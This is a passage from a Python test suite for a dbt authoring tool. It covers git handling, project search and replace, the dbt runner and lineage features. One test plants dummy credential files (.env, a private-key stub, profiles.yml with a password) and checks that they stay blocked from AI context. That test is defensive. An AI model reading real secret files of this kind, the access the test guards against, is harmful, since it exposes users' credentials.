        f"Expected pull guidance to explicitly identify uncommitted local modifications, got: {res_dirty.message}"
    )

    # Now commit local edit so branch has local unpushed commits AND remote commits (true divergence!)
    _git(work, "add", ".")
    _git(work, "commit", "-qm", "local diverged commit")
    st_div = git_status(dbt_root)
    assert st_div is not None and st_div.ahead == 1 and st_div.behind == 1
    res_div = git_pull_ff_only(dbt_root, st_div)
    assert not res_div.ok and res_div.diverged
    assert "unpushed" in res_div.message.lower() or "ahead" in res_div.message.lower() or "commit" in res_div.message.lower(), (
        f"Expected pull guidance to explicitly identify local unpushed commits, got: {res_div.message}"
    )


def test_3_5_host_cli_quirks_fork_enterprise_and_existing_pr(tmp_path, monkeypatch):
    """3.5 Enterprise GH_HOST, forked upstream/origin remotes, and graceful existing-PR fallback."""
    bare, work, dbt_root = _make_remote_clone(tmp_path)
    _git(work, "remote", "set-url", "origin", "https://git.corp.internal/alice/analytics.git")
    _git(work, "remote", "add", "upstream", "https://git.corp.internal/data-team/analytics.git")
    _git(work, "checkout", "-b", "feat/existing-pr")

    # Fake gh CLI that:
    # - records GH_HOST and args
    # - fails `pr create` with "already exists"
    # - succeeds `pr view --json ...` returning the existing PR URL
    log_file = tmp_path / "gh.log"
    fake_bin = tmp_path / "bin"
    fake_bin.mkdir()
    fake_py = fake_bin / "fake_gh.py"
    fake_py.write_text(
        "import json, os, pathlib, sys\n"
        f"pathlib.Path({str(log_file)!r}).open('a', encoding='utf-8').write(json.dumps({{'args': sys.argv[1:], 'GH_HOST': os.environ.get('GH_HOST', '')}}) + '\\n')\n"
        "args = sys.argv[1:]\n"
        "if args[:2] == ['pr', 'create']:\n"
        "    print('a pull request for branch \"feat/existing-pr\" into branch \"main\" already exists:\\nhttps://git.corp.internal/data-team/analytics/pull/42', file=sys.stderr)\n"
        "    sys.exit(1)\n"
        "if args[:2] == ['pr', 'view']:\n"
        "    print(json.dumps({'number': 42, 'title': 'Existing PR', 'url': 'https://git.corp.internal/data-team/analytics/pull/42', 'state': 'OPEN', 'isDraft': False, 'mergeStateStatus': 'CLEAN', 'statusCheckRollup': []}))\n"
        "    sys.exit(0)\n"
        "sys.exit(0)\n",
        encoding="utf-8",
        newline="\n",
    )
    if os.name == "nt":
        gh_exe = fake_bin / "gh.cmd"
        gh_exe.write_text(f'@"{sys.executable}" "{fake_py}" %*\r\n', encoding="utf-8")
    else:
        gh_exe = fake_bin / "gh"
        gh_exe.write_text(f'#!/bin/sh\nexec "{sys.executable}" "{fake_py}" "$@"\n', encoding="utf-8")
        gh_exe.chmod(0o755)

    monkeypatch.setenv("GH_HOST", "git.corp.internal")
    monkeypatch.setattr(shutil, "which", lambda name: str(gh_exe) if name == "gh" else (shutil.which_orig(name) if hasattr(shutil, "which_orig") else None))
    # Preserve real git binary lookup!
    real_git = subprocess.check_output(["where" if os.name == "nt" else "which", "git"], text=True).splitlines()[0].strip()
    monkeypatch.setattr(shutil, "which", lambda name: str(gh_exe) if name == "gh" else (real_git if name == "git" else None))

    st = git_status(dbt_root)
    assert st is not None
    host = detect_pr_host_cli(dbt_root, st)
    assert host is not None and host.kind == "gh"

    # Existing PR on this branch must NOT fail as an opaque error; it should recover & return the existing PR!
    pr = create_pull_request(dbt_root, st, title="My PR")
    assert pr.url == "https://git.corp.internal/data-team/analytics/pull/42"
    assert "existing" in pr.message.lower() or getattr(pr, "already_exists", False)
    logged = [json.loads(line) for line in log_file.read_text(encoding="utf-8").splitlines()]
    assert any(entry["GH_HOST"] == "git.corp.internal" for entry in logged)


# ===========================================================================
# GROUP 4: Project-Wide Search/Replace & Companion Files
# ===========================================================================

def test_4_1_cross_file_replace_atomicity_and_conflict_abort(tmp_path):
    """4.1 If file #9 of 15 changes externally before Apply, replace aborts cleanly leaving all 15 files untouched."""
    root = project(tmp_path)
    for i in range(1, 16):
        put(root, f"models/m_{i:02d}.sql", f"select old_token as col_{i}\n")

    plan = search_project(root, "old_token", replacement="new_token")
    assert len(plan.replaceable_files) == 15

    # Externally modify file #9 AFTER search ran!
    put(root, "models/m_09.sql", "select old_token, 999 as concurrent_edit\n")

    with pytest.raises(DbtError, match="m_09.sql"):
        apply_project_replace(plan)

    # Verify ZERO files were partially rewritten!
    for i in range(1, 16):
        text = (root / f"models/m_{i:02d}.sql").read_text(encoding="utf-8")
        assert "new_token" not in text, f"Partial write leaked into m_{i:02d}.sql!"
        if i == 9:
            assert "concurrent_edit" in text
        else:
            assert text == f"select old_token as col_{i}\n"


def test_4_2_binary_and_huge_file_traps(tmp_path):
    """4.2 Huge (>2MiB) JSON fixtures, binary NUL files, and lockfiles never crash or freeze search."""
    root = project(tmp_path)
    put(root, "models/ok.sql", "select 'needle' as v\n")
    # 3 MiB JSON fixture (> 2 MiB _FILE_LIMIT)
    huge = root / "fixtures" / "huge.json"
    huge.parent.mkdir(parents=True, exist_ok=True)
    huge.write_text('{"k":"' + ("needle_" * 450_000) + '"}\n', encoding="utf-8")
    # Binary NUL-byte file with .json extension
    binary = root / "fixtures" / "bad.json"
    binary.write_bytes(b'{"needle": "\x00\xff\xfe\x00"}\n')
    # Lockfiles
    put(root, "uv.lock", "needle\n")
    put(root, "poetry.lock", "needle\n")
    put(root, "package-lock.json", '{"name": "needle"}\n')

    files = DbtFiles(root)
    listed = set(files.paths())
    assert "uv.lock" not in listed
    assert "poetry.lock" not in listed
    assert "package-lock.json" not in listed, "package-lock.json lockfile must be excluded from editable/searchable files!"

    plan = search_project(root, "needle")
    matched_paths = {f.path for f in plan.files}
    assert "models/ok.sql" in matched_paths
    assert "fixtures/huge.json" not in matched_paths
    assert "fixtures/bad.json" not in matched_paths
    assert "package-lock.json" not in matched_paths


def test_4_3_secret_and_credential_leakage_into_ai_context(tmp_path):
    """4.3 Secrets remain blocked everywhere; .env.example/pyproject/.github are UI-editable yet strictly blocked from AI context."""
    root = project(tmp_path)
    put(root, "models/orders.sql", "select 1 as id\n")
    put(root, ".env", "API_KEY=supersecret\n")
    put(root, ".env.local", "DB_PASS=supersecret\n")
    put(root, ".env.example", "API_KEY=replace_me\n")
    put(root, "profiles.yml", "sample:\n  outputs:\n    dev:\n      password: secret\n")
    put(root, "server.pem", "-----BEGIN PRIVATE KEY-----\n")
    put(root, "credentials.json", '{"private_key": "secret"}\n')
    put(root, "pyproject.toml", "[project]\nname = 'x'\n")
    put(root, ".github/workflows/ci.yml", "name: ci\n")

    files = DbtFiles(root)
    ui_paths = set(files.paths())
    ai_paths = set(files.ai_paths())

    # Secrets strictly blocked from BOTH UI and AI
    for secret in (".env", ".env.local", "profiles.yml", "server.pem", "credentials.json"):
        assert secret not in ui_paths, f"Secret {secret} leaked into UI paths!"
        assert secret not in ai_paths, f"Secret {secret} leaked into AI paths!"
        assert not files.is_ai_readable(secret)
        with pytest.raises(DbtError):
            files.editable_path(secret)

    # Companion configs editable in UI, NEVER readable by AI!
    for comp in (".env.example", "pyproject.toml", ".github/workflows/ci.yml"):
        assert comp in ui_paths, f"Companion {comp} should be UI-editable!"
        assert files.editable_path(comp).is_file()
        assert comp not in ai_paths, f"Companion {comp} leaked into AI paths!"
        assert not files.is_ai_readable(comp)

    assert "models/orders.sql" in ui_paths and "models/orders.sql" in ai_paths
    assert files.is_ai_readable("models/orders.sql")


def test_4_4_symlink_loops_and_ignored_directories(tmp_path):
    """4.4 .git/.venv/venv/node_modules/target/dbt_packages stay excluded while .sqlfluff and .github/workflows work; symlink loops safe."""
    root = project(tmp_path)
    put(root, ".sqlfluff", "[sqlfluff]\n# needle\n")
    put(root, ".github/workflows/ci.yml", "name: needle\n")
    for excluded_dir in (".git", ".venv", "venv", "node_modules", "target", "dbt_packages"):
        put(root, f"{excluded_dir}/trap.sql", "select 'needle'\n")
        put(root, f"{excluded_dir}/trap.json", '{"k": "needle"}\n')

    # Try creating a symlink loop when OS privileges permit
    loop_link = root / "models" / "loop_back"
    loop_link.parent.mkdir(parents=True, exist_ok=True)
    try:
        os.symlink(root / "models", loop_link, target_is_directory=True)
    except (OSError, NotImplementedError):
        pass

    plan = search_project(root, "needle")
    found = {f.path for f in plan.files}
    assert ".sqlfluff" in found
    assert ".github/workflows/ci.yml" in found
    for p in found:
        top = Path(p).parts[0]
        assert top not in {".git", ".venv", "venv", "node_modules", "target", "dbt_packages"}, f"Ignored dir leaked: {p}"


# ===========================================================================
# GROUP 5: Core dbt Runner Additions
# ===========================================================================

def test_5_1_run_operation_args_serialization(tmp_path):
    """5.1 run-operation --args safely serializes quoted values, handles empty {}, and rejects malformed YAML."""
    root = project(tmp_path)
    put(root, "dbt_project.yml", "name: sample\nversion: '1.0'\nprofile: sample\nmodel-paths: ['models']\n")
    settings = _write_profile(tmp_path)

    # Dict with single and double quotes
    quoted_args = json.dumps({"msg": "it's \"quoted\"", "count": 3})
    op = prepare_dbt_run(str(root), "", "", settings, "run-operation", macro_name="pkg.my_macro", macro_args=quoted_args)
    args = op.args
    idx = args.index("--args")
    parsed_back = json.loads(args[idx + 1])
    assert parsed_back == {"msg": "it's \"quoted\"", "count": 3}
    # Copyable command omits private --args
    assert "--args" not in op.selection_command()

    # Empty dict {} must NOT fail or emit broken/invalid CLI args
    op_empty = prepare_dbt_run(str(root), "", "", settings, "run-operation", macro_name="pkg.my_macro", macro_args="{}")
    assert "run-operation" in op_empty.args and "pkg.my_macro" in op_empty.args
    if "--args" in op_empty.args:
        e_idx = op_empty.args.index("--args")
        assert op_empty.args[e_idx + 1] == "{}"

    # Non-mapping args rejected
    with pytest.raises(DbtError):
        prepare_dbt_run(str(root), "", "", settings, "run-operation", macro_name="pkg.my_macro", macro_args="[1, 2, 3]")


def test_5_2_full_refresh_blast_radius_guard(tmp_path):
    """5.2 --full-refresh warns explicitly when upstream incremental models are caught in +model+ selection."""
    root = project(tmp_path)
    put(root, "models/stg_events.sql", "{{ config(materialized='incremental') }}\nselect 1 as id\n")
    put(root, "models/fct_sessions.sql", "{{ config(materialized='table') }}\nselect id from {{ ref('stg_events') }}\n")
    index = DbtIndex(DbtFiles(root), {})

    from datapug_dbt import dbt_run
    guard_fn = getattr(dbt_run, "full_refresh_incremental_blast_radius", None)
    assert callable(guard_fn), "dbt_run must provide full_refresh_incremental_blast_radius() to warn about upstream incremental models"

    # +fct_sessions catches upstream incremental stg_events!
    upstream_inc = guard_fn(index, select="+fct_sessions")
    assert "stg_events" in upstream_inc, f"Expected stg_events in blast radius, got {upstream_inc}"

    # fct_sessions alone does NOT catch stg_events
    only_target = guard_fn(index, select="fct_sessions")
    assert "stg_events" not in only_target


@async_test
async def test_5_3_source_freshness_output_parsing(tmp_path):
    """5.3 dbt source freshness parses sources.json (without run_results.json) and surfaces [FRESH]/[STALE]/[FRESH!] badges."""
    root = project(tmp_path)
    put(root, "dbt_project.yml", "name: sample\nversion: '1.0'\nprofile: sample\nmodel-paths: ['models']\n")
    put(root, "models/sources.yml", (
        "version: 2\nsources:\n  - name: raw\n    tables:\n"
        "      - name: fresh_tbl\n      - name: stale_tbl\n      - name: err_tbl\n"
    ))
    settings = _write_profile(tmp_path)

    fake_script = tmp_path / "fake_dbt_sf.py"
    fake_script.write_text(
        "import json, pathlib, sys\n"
        "args = sys.argv[1:]\n"
        "out = pathlib.Path(args[args.index('--output') + 1])\n"
        "out.parent.mkdir(parents=True, exist_ok=True)\n"
        "inv = '11111111-2222-3333-4444-555555555555'\n"
        "print(json.dumps({'info': {'name': 'MainReportVersion', 'code': 'A001', 'invocation_id': inv, 'msg': 'Running'}, 'data': {}}), flush=True)\n"
        "payload = {\n"
        "  'metadata': {'dbt_schema_version': 'https://schemas.getdbt.com/dbt/sources/v3.json', 'invocation_id': inv},\n"
        "  'results': [\n"
        "    {'unique_id': 'source.sample.raw.fresh_tbl', 'status': 'pass', 'execution_time': 0.1},\n"
        "    {'unique_id': 'source.sample.raw.stale_tbl', 'status': 'warn', 'execution_time': 0.2},\n"
        "    {'unique_id': 'source.sample.raw.err_tbl', 'status': 'error', 'execution_time': 0.3},\n"
        "  ],\n"
        "}\n"
        "out.write_text(json.dumps(payload), encoding='utf-8')\n"
        "sys.exit(1)\n",
        encoding="utf-8",
        newline="\n",
    )
    run = prepare_dbt_run(str(root), "", "", settings, "source-freshness")
    run = replace(run, runtime=DbtRuntime("fake", (sys.executable, str(fake_script))))
    res = await run.execute()
    by_id = {n.unique_id: n for n in res.nodes}
    assert by_id["source.sample.raw.fresh_tbl"].status == "pass"
    assert by_id["source.sample.raw.stale_tbl"].status == "warn"
    assert by_id["source.sample.raw.err_tbl"].status == "error"

    # Verify freshness badges show up in UI badge model
    app = DataPugApp(Session({}, data_dir=tmp_path / "ws"))
    async with app.run_test(size=(120, 36)) as pilot:
        assert app.set_dbt_enabled(True)
        assert app.set_dbt_project_dir(str(root), target_settings=settings)
        await pilot.pause()
        idx = DbtIndex(DbtFiles(root), {})
        rec = RunRecord(
            id="sf-1", workspace=app._workspace_key, project=str(root), label="Source freshness",
            file="", target="sample / dev", status="failed", exit_code=1, started=time(), finished=time(),
            nodes={n.unique_id: RunNode(n.unique_id, n.status, n.reason, n.path, n.row, n.source_revision) for n in res.nodes},
        )
        app.runs.records.insert(0, rec)
        app.dbt_authoring._index = idx
        badges = collect_workspace_badges(app)
        fresh_key = next(k for k, r in idx.resources.items() if r.kind == "source" and r.name == "fresh_tbl")
        stale_key = next(k for k, r in idx.resources.items() if r.kind == "source" and r.name == "stale_tbl")
        err_key = next(k for k, r in idx.resources.items() if r.kind == "source" and r.name == "err_tbl")
        assert badges.for_node(fresh_key).freshness_token() == "[FRESH]"
        assert badges.for_node(stale_key).freshness_token() == "[STALE]"
        assert badges.for_node(err_key).freshness_token() == "[FRESH!]"


@async_test
async def test_5_4_indirect_selection_semantics_match_dbt_ls(tmp_path, monkeypatch):
    """5.4 --indirect-selection flag passed to dbt ls matches actual execution and separates indirect tests."""
    root = project(tmp_path)
    put(root, "dbt_project.yml", "name: sample\nversion: '1.0'\nprofile: sample\nmodel-paths: ['models']\n")
    put(root, "models/a.sql", "select 1 as id\n")
    put(root, "models/b.sql", "select id from {{ ref('a') }}\n")
    put(root, "models/schema.yml", (
        "version: 2\nmodels:\n  - name: a\n    columns:\n      - name: id\n        data_tests: [not_null]\n"
    ))
    settings = _write_profile(tmp_path)
    index = DbtIndex(DbtFiles(root), {})
    graph = LineageGraph(index, {})
    a_key = next(k for k, n in graph.nodes.items() if n.display_name == "a")

    from datapug_dbt import dbt_run
    captured_args: list[tuple[str, ...]] = []

    async def fake_execute(run, args, events):
        captured_args.append(tuple(args))
        events.invocation = "inv-ind"
        ind = args[args.index("--indirect-selection") + 1] if "--indirect-selection" in args else "eager"
        events.listed.append("model.sample.a")
        events.list_count += 1
        if ind != "empty":
            events.listed.append("test.sample.not_null_a_id.0123456789")
            events.list_count += 1
        return 0

    monkeypatch.setattr(dbt_run, "_execute", fake_execute)

    for mode in ("eager", "cautious", "buildable", "empty"):
        captured_args.clear()
        spec = GraphSelectionSpec(selected_keys=(a_key,), indirect_selection=mode)
        scope, run = await resolve_execution_scope_via_dbt_ls(str(root), settings, spec, graph, verb="build")
        # Both actual run args and first dbt ls call must carry identical --indirect-selection <mode>
        exec_args = run.args
        assert "--indirect-selection" in exec_args
        assert exec_args[exec_args.index("--indirect-selection") + 1] == mode
        assert "--indirect-selection" in captured_args[0]
        assert captured_args[0][captured_args[0].index("--indirect-selection") + 1] == mode
        if mode == "empty":
            assert scope.indirect_test_ids == ()
        else:
            assert scope.indirect_test_ids == ("test.sample.not_null_a_id.0123456789",)


# ===========================================================================
# GROUP 6: First-Class Exposures & Lineage Graph Continuity
# ===========================================================================

def test_6_1_exposure_depends_on_syntax_variations(tmp_path):
    """6.1 Exposure depends_on parses & resolves ref(m), ref(pkg, m), ref(m, v=1), source(s, t), and metric(m)."""
    root = project(tmp_path)
    put(root, "dbt_project.yml", "name: sample\nversion: '1.0'\nmodel-paths: ['models']\n")
    put(root, "models/stg_orders.sql", "select 1 as id\n")
    put(root, "models/orders_v1.sql", "select 1 as id\n")
    put(root, "models/orders_v2.sql", "select 1 as id\n")
    put(root, "models/schema.yml", (
        "version: 2\n"
        "models:\n"
        "  - name: orders\n"
        "    versions:\n"
        "      - v: 1\n"
        "      - v: 2\n"
        "sources:\n"
        "  - name: raw\n"
        "    tables:\n"
        "      - name: events\n"
        "metrics:\n"
        "  - name: daily_revenue\n"
        "    label: Daily Revenue\n"
        "    type: simple\n"
    ))
    # Include an external package model via manifest.json
    manifest = {
        "metadata": {"dbt_schema_version": "https://schemas.getdbt.com/dbt/manifest/v12.json", "project_name": "sample"},
        "nodes": {
            "model.other_pkg.ext_users": {
                "unique_id": "model.other_pkg.ext_users",
                "resource_type": "model",
                "package_name": "other_pkg",
                "name": "ext_users",
                "original_file_path": "models/ext_users.sql",
                "depends_on": {"nodes": []},
            }
        },
        "sources": {}, "exposures": {}, "metrics": {}, "semantic_models": {}, "macros": {},
    }
    put(root, "target/manifest.json", json.dumps(manifest))
    put(root, "models/exposures.yml", (
        "version: 2\n"
        "exposures:\n"
        "  - name: executive_pack\n"
        "    type: dashboard\n"
        "    owner:\n"
        "      name: Alice\n"
        "    depends_on:\n"
        "      - ref('stg_orders')\n"
        "      - ref('other_pkg', 'ext_users')\n"
        "      - ref('orders', v=1)\n"
        "      - ref('orders', version=2)\n"
        "      - source('raw', 'events')\n"
        "      - metric('daily_revenue')\n"
    ))

    index = DbtIndex(DbtFiles(root), {}, include_artifact=True)
    exp = next(iter(index.exposures.values()))
    assert exp.unresolved_depends_on == (), f"Unresolved exposure dependencies: {exp.unresolved_depends_on}"
    assert len(exp.resolved_depends_on) == 6
    issues = validate_exposure(exp, index, existing_key=exp.key)
    assert not any(i.severity == "error" for i in issues), f"Unexpected validation errors: {issues}"


def test_6_2_yaml_comment_and_formatting_preservation(tmp_path):
    """6.2 Editing exposures and adding column tests preserve human comments, blank lines, and custom key ordering."""
    root = project(tmp_path)
    put(root, "models/orders.sql", "select 1 as order_id\n")
    put(root, "models/schema.yml", (
        "# Top schema comment\n"
        "version: 2\n\n"
        "models:\n"
        "  # Important model comment\n"
        "  - name: orders\n"
        "    description: Core orders\n"
        "    columns:\n"
        "      # Primary key comment\n"
        "      - name: order_id\n"
        "        description: PK\n"
    ))
    put(root, "models/exposures.yml", (
        "# File header comment\n"
        "version: 2\n\n"
        "exposures:\n"
        "  # Team dashboard comment\n"
        "  - name: exec_board\n"
        "    owner:\n"
        "      name: Alice  # owner inline comment\n"
        "      email: alice@example.com\n"
        "    type: dashboard\n"
        "    # Dependency comment inside edited exposure\n"
        "    depends_on:\n"
        "      - ref('orders')\n\n"
        "  # Sibling exposure comment\n"
        "  - name: ops_board\n"
        "    type: application\n"
        "    owner:\n"
        "      name: Bob\n"
    ))

    # 1. Add column test preserves all schema.yml comments
    proj = DbtFiles(root)
    model = proj.model("models/orders.sql")
    assert model is not None
    before_schema = proj.read("models/schema.yml")
    after_schema = add_column_test(model, before_schema, "order_id", "not_null")
    assert "# Top schema comment" in after_schema
    assert "# Important model comment" in after_schema
    assert "# Primary key comment" in after_schema

    # 2. Edit exposure preserves BOTH sibling comments AND comments/key-order inside the edited exposure!
    index = DbtIndex(proj, {})
    existing = next(e for e in index.exposures.values() if e.name == "exec_board")
    spec = ExposureSpec(
        name="exec_board",
        type="dashboard",
        owner_name="Alice",
        owner_email="alice@example.com",
        description="Updated exec board description",
        depends_on=("ref('orders')",),
    )
    plan = plan_create_or_edit_exposure(proj, index, spec, existing=existing)
    assert "# File header comment" in plan.after_text
    assert "# Sibling exposure comment" in plan.after_text
    assert "# owner inline comment" in plan.after_text, "Inline comment inside edited exposure was stripped!"
    assert "# Dependency comment inside edited exposure" in plan.after_text, "Comment inside edited exposure was stripped!"
    # Custom key order preserved: owner appeared before type in original YAML
    assert plan.after_text.index("owner:") < plan.after_text.index("type: dashboard"), "Custom key ordering was overwritten!"


@async_test
async def test_6_3_graph_selection_vs_dbt_ls_latency_explicit_trigger(tmp_path, monkeypatch):
    """6.3 Navigating and multi-selecting graph nodes NEVER triggers dbt ls; only explicit Resolve calls list_nodes."""
    root = project(tmp_path)
    put(root, "models/a.sql", "select 1 as id\n")
    put(root, "models/b.sql", "select id from {{ ref('a') }}\n")
    put(root, "models/c.sql", "select id from {{ ref('b') }}\n")

    from datapug_dbt.dbt_run import DbtRun
    ls_calls = 0

    async def spy_list_nodes(self):
        nonlocal ls_calls
        ls_calls += 1
        return (("model.sample.a",), 1)

    monkeypatch.setattr(DbtRun, "list_nodes", spy_list_nodes)

    app = DataPugApp(Session({}, data_dir=tmp_path / "ws"))
    async with app.run_test(size=(140, 44)) as pilot:
        await open_home(app, pilot, root)
        app.open_dbt_file(str(root), "models/b.sql")
        await pilot.press("alt+l")
        await feedback_ready(app, pilot)
        canvas = app.query_one(LineageCanvas)

        # Navigate, multi-select with Space, toggle columns — ZERO dbt ls calls!
        await pilot.press("space", "right", "space", "left", "left", "space", "c")
        await pilot.pause(0.2)
        assert len(canvas.multi_selected) >= 2
        assert ls_calls == 0, f"dbt ls must NOT run during interactive graph navigation/selection (called {ls_calls} times)"


@async_test
async def test_6_4_graph_node_action_state_sync_after_rename(tmp_path):
    """6.4 Renaming a model from a lineage graph node re-anchors focused_key & root to the renamed node."""
    root = project(tmp_path)
    put(root, "models/old_model.sql", "select 1 as id\n")
    put(root, "models/downstream.sql", "select id from {{ ref('old_model') }}\n")

    app = DataPugApp(Session({}, data_dir=tmp_path / "ws"))
    async with app.run_test(size=(140, 44)) as pilot:
        await open_home(app, pilot, root)
        app.open_dbt_file(str(root), "models/old_model.sql")
        await pilot.press("alt+l")
        await feedback_ready(app, pilot)
        canvas = app.query_one(LineageCanvas)
        assert canvas.graph is not None
        assert canvas.graph.node(canvas.focused_key).display_name == "old_model"

        # Apply model rename old_model -> new_model and trigger finish_dbt_rename
        plan = plan_rename(DbtFiles(root), "models/old_model.sql", "new_model")
        saved = apply_rename(DbtFiles(root), plan)
        app.finish_dbt_rename(str(root), plan, saved)
        await feedback_ready(app, pilot)
        await pilot.pause(0.2)

        assert canvas.graph is not None
        new_key = next((k for k, n in canvas.graph.nodes.items() if n.display_name == "new_model"), "")
        assert new_key
        assert canvas.focused_key == new_key, (
            f"Expected lineage focus to re-anchor to {new_key!r} (new_model), got {canvas.focused_key!r}"
        )
        assert app.lineage.root == new_key


# ===========================================================================
# GROUP 7: Evidence Transparency & Before/After Diff Topology (Phase 6)
# ===========================================================================

@async_test
async def test_7_1_stale_badge_invalidation_on_keystroke(tmp_path):
    """7.1 Editing a single char immediately downgrades a passing badge to stale; upstream failure attributes [UP-FAIL]."""
    root = project(tmp_path)
    put(root, "models/stg_orders.sql", "select 1 as order_id\n")
    put(root, "models/fct_orders.sql", "select order_id from {{ ref('stg_orders') }}\n")
    orig_rev = DbtFiles(root).read("models/stg_orders.sql").revision

    app = DataPugApp(Session({}, data_dir=tmp_path / "ws"))
    async with app.run_test(size=(130, 40)) as pilot:
        await open_home(app, pilot, root)
        app.open_dbt_file(str(root), "models/stg_orders.sql")
        await pilot.pause()
        idx = DbtIndex(DbtFiles(root), {})
        app.dbt_authoring._index = idx
        stg_key = next(k for k, r in idx.resources.items() if r.kind == "model" and r.name == "stg_orders")
        fct_key = next(k for k, r in idx.resources.items() if r.kind == "model" and r.name == "fct_orders")

        # Record a passing run at orig_rev
        pass_rec = RunRecord(
            id="run-pass-1", workspace=app._workspace_key, project=str(root),
            label="Build model", file="models/stg_orders.sql", target="sample / dev",
            status="succeeded", exit_code=0, started=time() - 5, finished=time() - 4,
            nodes={
                "model.sample.stg_orders": RunNode(
                    "model.sample.stg_orders", "success", "", "models/stg_orders.sql", 0, orig_rev,
                )
            },
        )
        app.runs.records.insert(0, pass_rec)
        badges_before = collect_workspace_badges(app)
        nb_before = badges_before.for_node(stg_key)
        assert getattr(nb_before, "run_status", "") == "pass"
        assert getattr(nb_before, "run_stale", True) is False
        assert "sample / dev" in getattr(nb_before, "run_target", "")

        # Now type a SINGLE character in stg_orders.sql (unsaved draft!)
        app.editor.load_text("select 1 as order_id -- edited\n")
        app._capture_workspace()

        badges_after = collect_workspace_badges(app)
        nb_after = badges_after.for_node(stg_key)
        assert getattr(nb_after, "run_stale", False) is True, "Pre-edit pass must immediately become stale after editing!"
        assert getattr(nb_after, "run_status", "") == "stale_pass"
        assert "[PASS·STALE]" in nb_after.plain_tokens()

        # Upstream failure attribution: when stg_orders fails, downstream fct_orders gets [UP-FAIL]!
        fail_rec = RunRecord(
            id="run-fail-2", workspace=app._workspace_key, project=str(root),
            label="Build model", file="models/stg_orders.sql", target="sample / dev",
            status="failed", exit_code=1, started=time(), finished=time(),
            nodes={
                "model.sample.stg_orders": RunNode(
                    "model.sample.stg_orders", "error", "division by zero", "models/stg_orders.sql", 0, orig_rev,
                )
            },
        )
        app.runs.records.insert(0, fail_rec)
        badges_fail = collect_workspace_badges(app)
        fct_badge = badges_fail.for_node(fct_key)
        assert "stg_orders" in getattr(fct_badge, "upstream_failed_by", ())
        assert "[UP-FAIL]" in fct_badge.plain_tokens()


def test_7_2_dynamic_jinja_false_negatives_provenance(tmp_path):
    """7.2 Per-node/edge provenance explicitly explains dynamic Jinja (for/if/run_query/union_relations/get_columns)."""
    root = project(tmp_path)
    put(root, "models/stg_a.sql", "select 1 as id, 10 as amt\n")
    put(root, "models/dyn_union.sql", (
        "{% set cols = adapter.get_columns_in_relation(ref('stg_a')) %}\n"
        "select\n"
        "  {% for c in var('extra_cols') %}{{ c }},{% endfor %}\n"
        "  id\n"
        "from {{ dbt_utils.union_relations(relations=[ref('stg_a')]) }}\n"
        "{% if is_incremental() %}where id > 0{% endif %}\n"
    ))
    index = DbtIndex(DbtFiles(root), {})
    analyses = {
        key: analyze_file(index, res.path, index.read(res.path), "postgres", SchemaContext())
        for key, res in index.resources.items()
        if res.kind == "model" and res.path
    }
    graph = LineageGraph(index, analyses)

    node_evidence = getattr(graph, "node_evidence", None)
    assert node_evidence is not None, "LineageGraph must expose per-node node_evidence provenance"
    dyn_key = next(k for k, n in graph.nodes.items() if n.display_name == "dyn_union")
    ev = node_evidence[dyn_key]
    assert "dynamic_jinja" in ev.sources
    explanation = graph.explain_node(dyn_key)
    assert "dynamic jinja" in explanation.lower()
    # Must mention concrete detected construct(s) rather than just saying 'no upstream columns'
    assert any(tok in explanation.lower() for tok in ("for", "if", "union_relations", "get_columns_in_relation"))


def test_7_3_historical_deleted_nodes_without_baseline_artifacts(tmp_path):
    """7.3 Before/after topology distinguishes raw-SQL inferred deleted nodes vs manifest-verified deleted nodes and tracks edge diffs."""
    repo = tmp_path / "topo_repo"
    repo.mkdir()
    _init_git_repo(repo)
    dbt_root = project(repo)
    put(dbt_root, "models/stg_a.sql", "select 1 as id\n")
    put(dbt_root, "models/int_mid.sql", "select id from {{ ref('stg_a') }}\n")
    put(dbt_root, "models/fct_b.sql", "select id from {{ ref('int_mid') }}\n")
    _git(repo, "add", ".")
    _git(repo, "commit", "-qm", "base topology")

    # Delete int_mid and rewire fct_b directly to stg_a
    (dbt_root / "models/int_mid.sql").unlink()
    put(dbt_root, "models/fct_b.sql", "select id from {{ ref('stg_a') }}\n")

    mgr = DiffStateManager(dbt_root, cache_dir=tmp_path / "shadow")
    mgr.refresh()
    index = DbtIndex(DbtFiles(dbt_root), {})
    graph = LineageGraph(index, {})

    # Case A: WITHOUT baseline manifest.json -> baseline_incomplete=True, explicitly notes inferred from raw SQL!
    report_raw = analyze_lineage_diff(mgr, index=index, graph=graph)
    assert getattr(report_raw, "baseline_incomplete", None) is True
    assert any("raw sql" in note.lower() or "manifest" in note.lower() for note in getattr(report_raw, "baseline_notes", ()))
    edge_diffs = getattr(report_raw, "edge_diffs", ())
    assert edge_diffs, "LineageImpactReport must expose before/after edge_diffs (added/removed/rewired)"
    statuses = {ed.status for ed in edge_diffs}
    assert "removed" in statuses and ({"added", "rewired"} & statuses)
    deleted_mid = next((n for n in report_raw.deleted_nodes if n.name == "int_mid"), None)
    assert deleted_mid is not None
    assert getattr(deleted_mid, "baseline_source", "") == "raw_sql"

    # Case B: WITH baseline manifest.json -> baseline_incomplete=False, deleted node verified from baseline manifest!
    baseline_manifest = {
        "nodes": {
            "model.sample.stg_a": {"resource_type": "model", "name": "stg_a", "original_file_path": "models/stg_a.sql", "depends_on": {"nodes": []}},
            "model.sample.int_mid": {"resource_type": "model", "name": "int_mid", "original_file_path": "models/int_mid.sql", "depends_on": {"nodes": ["model.sample.stg_a"]}},
            "model.sample.fct_b": {"resource_type": "model", "name": "fct_b", "original_file_path": "models/fct_b.sql", "depends_on": {"nodes": ["model.sample.int_mid"]}},
        },
        "sources": {},
    }
    report_manifest = analyze_lineage_diff(mgr, index=index, graph=graph, base_manifest=baseline_manifest)
    assert getattr(report_manifest, "baseline_incomplete", None) is False
    deleted_mid_m = next((n for n in report_manifest.deleted_nodes if n.name == "int_mid"), None)
    assert deleted_mid_m is not None
    assert getattr(deleted_mid_m, "baseline_source", "") == "manifest"


def test_7_4_row_filter_influence_opt_in_and_low_false_positives(tmp_path):
    """7.4 Influence mode is opt-in, never pollutes column_edges, distinguishes safe unique-key joins vs fanout risks, and surfaces filters/grain shifts."""
    root = project(tmp_path)
    put(root, "models/orders.sql", "select 1 as order_id, 10 as customer_id, 'completed' as order_status, 50 as amount\n")
    put(root, "models/dim_customers.sql", "select 10 as customer_id, 'Acme' as customer_name\n")
    put(root, "models/order_items.sql", "select 1 as order_id, 99 as item_id\n")
    put(root, "models/schema.yml", (
        "version: 2\nmodels:\n"
        "  - name: dim_customers\n"
        "    columns:\n"
        "      - name: customer_id\n"
        "        data_tests: [unique, not_null]\n"
    ))
    put(root, "models/fct_order_totals.sql", (
        "select\n"
        "  o.order_id,\n"
